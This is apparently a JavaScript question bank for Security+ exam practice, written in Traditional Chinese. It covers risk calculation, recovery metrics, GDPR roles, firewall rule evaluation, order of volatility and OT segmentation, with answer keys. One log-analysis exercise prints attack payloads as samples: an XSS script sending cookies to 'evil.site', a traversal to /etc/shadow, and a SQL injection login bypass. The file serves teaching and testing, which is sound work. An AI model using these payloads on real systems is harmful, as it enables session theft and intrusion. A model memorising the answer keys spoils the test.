    explanation: "Policy（政策）、Standard（標準）與 Procedure（程序）皆屬強制性文件；Guideline（指引）則為彈性參考建議。"
  },

  // ===== Chapter 17 =====
  {
    id: "q17-1", chapter: 17, domain: "5.0", objective: "5.2", difficulty: "中等",
    question: "某座機房伺服器資產價值（AV）為 $200,000，若發生嚴重淹水預期將造成 40% 毀損（EF = 0.4），歷史統計該區域每 4 年發生一次淹水（ARO = 0.25）。請問該風險的年度預期損失（ALE）為何？",
    options: ["$80,000", "$20,000", "$50,000", "$10,000"],
    answer: 1,
    explanation: "先算 SLE = AV × EF = $200,000 × 0.4 = $80,000；再算 ALE = SLE × ARO = $80,000 × 0.25 = $20,000。"
  },
  {
    id: "q17-2", chapter: 17, domain: "3.0", objective: "3.4", difficulty: "基礎",
    question: "業務衝擊分析（BIA）明訂：「訂單資料庫若發生毀損，最多僅能容忍遺失 15 分鐘內的新增交易資料」。這項指標定義了哪一個復原參數？",
    options: ["RTO（復原時間目標）", "RPO（復原點目標）", "MTBF（平均無故障時間）", "ALE（年度預期損失）"],
    answer: 1,
    explanation: "RPO（Recovery Point Objective）衡量組織最多能容忍遺失多久的資料量，直接決定備份或資料複寫的頻率；RTO 則是停機後須恢復服務的時間上限。"
  },
  {
    id: "q17-3", chapter: 17, domain: "5.0", objective: "5.2", difficulty: "基礎",
    question: "一間電商公司收集歐盟客戶地址與消費紀錄，並委託第三方雲端簡訊平台發送出貨通知。依據 GDPR 隱私角色定義，該「電商公司」與「第三方簡訊平台」分別扮演什麼角色？",
    options: ["皆為資料當事人（Data Subject）", "電商公司為資料控管者（Data Controller）；簡訊平台為資料處理者（Data Processor）", "電商公司為資料處理者；簡訊平台為資料控管者", "電商公司為 DPO；簡訊平台為稽核員"],
    answer: 1,
    explanation: "決定為何與如何蒐集使用個資的主體是 Data Controller（電商公司）；受委託依指示代為處理資料的外部廠商則是 Data Processor（簡訊平台）。"
  }
];

window.SY0_PBQS = [
  {
    id: "pbq-1",
    title: "PBQ-1：防火牆 ACL 規則 Top-Down 判讀實戰",
    chapters: [12],
    objectives: ["3.2", "4.5"],
    scenario: "下表為企業邊界無狀態防火牆（Stateless Firewall）由上而下（Top-Down）套用的 ACL 規則。請依據「首次命中即生效＋最底層 Implicit Deny」原則，判斷下方 4 筆封包流量會被放行（ALLOW）還是阻擋（DENY）。",
    rules: [
      { no: 1, action: "DENY", proto: "TCP", src: "10.10.20.55/32", dst: "ANY", port: "ANY", note: "封鎖遭感染主機" },
      { no: 2, action: "ALLOW", proto: "TCP", src: "10.10.20.0/24", dst: "172.16.1.10/32", port: "443", note: "允許內網 HTTPS 存取 DMZ Web" },
      { no: 3, action: "ALLOW", proto: "TCP", src: "10.10.99.5/32", dst: "192.168.50.0/24", port: "22", note: "僅允許 Jump Server SSH 連入管理網段" },
      { no: 4, action: "DENY", proto: "TCP", src: "ANY", dst: "192.168.50.0/24", port: "502", note: "禁止跨區直接存取工控 Modbus TCP" },
      { no: 5, action: "DENY (Implicit)", proto: "ANY", src: "ANY", dst: "ANY", port: "ANY", note: "預設隱含全拒絕" }
    ],
    type: "select-rows",
    items: [
      {
        label: "封包 A：TCP | 來源 10.10.20.55 → 目的 172.16.1.10 : Port 443",
        options: ["ALLOW", "DENY"],
        answer: "DENY",
        explain: "雖然 10.10.20.55 屬於 10.10.20.0/24，但防火牆採 Top-Down 首次命中原則，它先命中 Rule #1（DENY 10.10.20.55），不會繼續比對 Rule #2！"
      },
      {
        label: "封包 B：TCP | 來源 10.10.20.18 → 目的 172.16.1.10 : Port 443",
        options: ["ALLOW", "DENY"],
        answer: "ALLOW",
        explain: "未命中 Rule #1，接著完全符合 Rule #2（10.10.20.0/24 → 172.16.1.10:443），因此放行 ALLOW。"
      },
      {
        label: "封包 C：TCP | 來源 10.10.99.5 → 目的 192.168.50.20 : Port 22",
        options: ["ALLOW", "DENY"],
        answer: "ALLOW",
        explain: "來源為 Jump Server（10.10.99.5）透過 SSH（22）存取 192.168.50.0/24，命中 Rule #3 放行 ALLOW。"
      },
      {
        label: "封包 D：TCP | 來源 10.10.20.18 → 目的 172.16.1.10 : Port 80",
        options: ["ALLOW", "DENY"],
        answer: "DENY",
        explain: "Rule #2 僅放行 Port 443（HTTPS），HTTP Port 80 未命中任何放行規則，最後落入 Rule #5 Implicit Deny 被阻擋！"
      }
    ]
  },
  {
    id: "pbq-2",
    title: "PBQ-2：安全 Log 與入侵指標（IoC）攻擊判讀",
    chapters: [4, 6, 14],
    objectives: ["2.4", "4.9"],
    scenario: "你是 SOC 值班分析師，SIEM 跳出 4 筆來自不同設備的異常日誌。請為每筆日誌判斷正確的攻擊手法！",
    type: "select-rows",
    items: [
      {
        label: 'Web Log: 203.0.113.9 - "GET /search?q=<script>fetch(\'http://evil.site/?c=\'+document.cookie)</script> HTTP/1.1" 200',
        options: ["SQL Injection", "Cross-Site Scripting (XSS)", "Directory Traversal", "Password Spraying"],
        answer: "Cross-Site Scripting (XSS)",
        explain: "URL 參數注入 `<script>` JavaScript 企圖將受害者 `document.cookie` 外傳至惡意站台，是典型 Reflected XSS。"
      },
      {
        label: 'Web Log: 198.51.100.44 - "GET /download?file=../../../../etc/shadow HTTP/1.1" 403',
        options: ["SQL Injection", "Cross-Site Scripting (XSS)", "Directory Traversal", "ARP Spoofing"],
        answer: "Directory Traversal",
        explain: "利用連續 `../` 跳脫網頁根目錄企圖讀取系統敏感檔案 `/etc/shadow`，屬於路徑遍歷（Directory / Path Traversal）。"
      },
      {
        label: 'Auth Log: 192.0.2.77 failed login for alice, bob, carol, dave, erin (1 attempt each within 30s, same hash)',
        options: ["Buffer Overflow", "Password Spraying", "Directory Traversal", "DNS Poisoning"],
        answer: "Password Spraying",
        explain: "單一來源 IP 在短時間內針對大量不同帳號各試一次相同密碼以規避帳號鎖定，正是 Password Spraying。"
      },
      {
        label: 'Web Log: 203.0.113.50 - "POST /login user=admin\' OR \'1\'=\'1\'--&pass=x HTTP/1.1" 302',
        options: ["SQL Injection", "Cross-Site Scripting (XSS)", "Password Spraying", "ICMP Flood"],
        answer: "SQL Injection",
        explain: "注入 `' OR '1'='1'--` 使 SQL WHERE 條件恆為真並註解後續密碼檢查，直接繞過登入驗證（HTTP 302 導向成功頁）。"
      }
    ]
  },
  {
    id: "pbq-3",
    title: "PBQ-3：數位鑑識證據易失性順序（Order of Volatility）排序",
    chapters: [15],
    objectives: ["4.8"],
    scenario: "依據 RFC 3227 與 SY0-701 考綱，請為以下 5 項證據來源指定正確的擷取優先順序（1 = 最易消失、必須最先擷取；5 = 最持久、最後擷取）。",
    type: "select-rows",
    items: [
      {
        label: "CPU 暫存器與硬體快取（Registers & CPU Cache）",
        options: ["1（最優先）", "2", "3", "4", "5（最後）"],
        answer: "1（最優先）",
        explain: "CPU Registers 與 Cache 以奈秒速度變動，易失性最高，排第 1。"
      },
      {
        label: "系統記憶體（RAM）、活躍網路連線與 ARP / 路由表",
        options: ["1（最優先）", "2", "3", "4", "5（最後）"],
        answer: "2",
        explain: "RAM 與執行中系統狀態一斷電便清空，排第 2。"
      },
      {
        label: "暫存檔案與系統分頁檔（Temp Files / Swap）",
        options: ["1（最優先）", "2", "3", "4", "5（最後）"],
        answer: "3",
        explain: "系統運行期間極易被覆寫，排第 3。"
      },
      {
        label: "本機硬碟與非揮發性儲存媒體（Local HDD / SSD）",
        options: ["1（最優先）", "2", "3", "4", "5（最後）"],
        answer: "4",
        explain: "斷電後仍可保存，使用 Write Blocker 製作位元級映像，排第 4。"
      },
      {
        label: "異地離線歸檔備份媒體（Offline Archival Backups）",
        options: ["1（最優先）", "2", "3", "4", "5（最後）"],
        answer: "5（最後）",
        explain: "已離線保存最不易變動，排在最後（第 5）。"
      }
    ]
  },
  {
    id: "pbq-4",
    title: "PBQ-4：企業與 OT / ICS 工控安全網路分段配置",
    chapters: [11, 12],
    objectives: ["3.1", "3.2"],
    scenario: "某智慧工廠正在規劃網路安全架構，請為以下 4 個節點／需求選擇最適當的安全區域或架構控制。",
    type: "select-rows",
    items: [
      {
        label: "對外提供客戶查詢訂單的企業官網伺服器",
        options: ["Screened Subnet (DMZ)", "Jump Server（跳板機）", "Air-Gap 獨立工控網段", "單向資料二極體（Data Diode）"],
        answer: "Screened Subnet (DMZ)",
        explain: "對外公開的 Web 伺服器必須放置於 DMZ（Screened Subnet），即使被攻破也不會直接暴露內部企業與工控網段。"
      },
      {
        label: "控制高危產線的核心 PLC 與 HMI，嚴禁任何網際網路連線",
        options: ["Screened Subnet (DMZ)", "Jump Server（跳板機）", "Air-Gap 獨立工控網段", "公有雲 SaaS"],
        answer: "Air-Gap 獨立工控網段",
        explain: "關鍵工控 OT 區域應實體氣隙（Air-Gap）或極度嚴格隔離，切斷來自外網與辦公 IT 網段的直接攻擊路徑。"
      },
      {
        label: "維運工程師需從辦公網段以 MFA 連線進入管理防火牆與 OT 監控站，並全程錄影稽核",
        options: ["Screened Subnet (DMZ)", "Jump Server（跳板機）", "開放無線 Guest Wi-Fi", "Port Forwarding"],
        answer: "Jump Server（跳板機）",
        explain: "所有跨區維運應強制經由強化過的 Jump Server（Bastion Host）集中驗證、MFA 與紀錄稽核，禁止辦公電腦直連工控主機。"
      },
      {
        label: "工廠需將產線即時良率數據「單向」送往企業看板，但硬體層面絕對不允許任何回傳封包進入工控網",
        options: ["Screened Subnet (DMZ)", "雙向 VPN Tunnel", "Air-Gap（完全斷聯）", "單向資料二極體（Data Diode）"],
        answer: "單向資料二極體（Data Diode）",
        explain: "Data Diode 利用光學單向傳輸硬體特性，在允許資料單向流出（OT → IT）的同時，從物理層徹底杜絕外部指令回灌攻擊。"
      }
    ]
  }
];
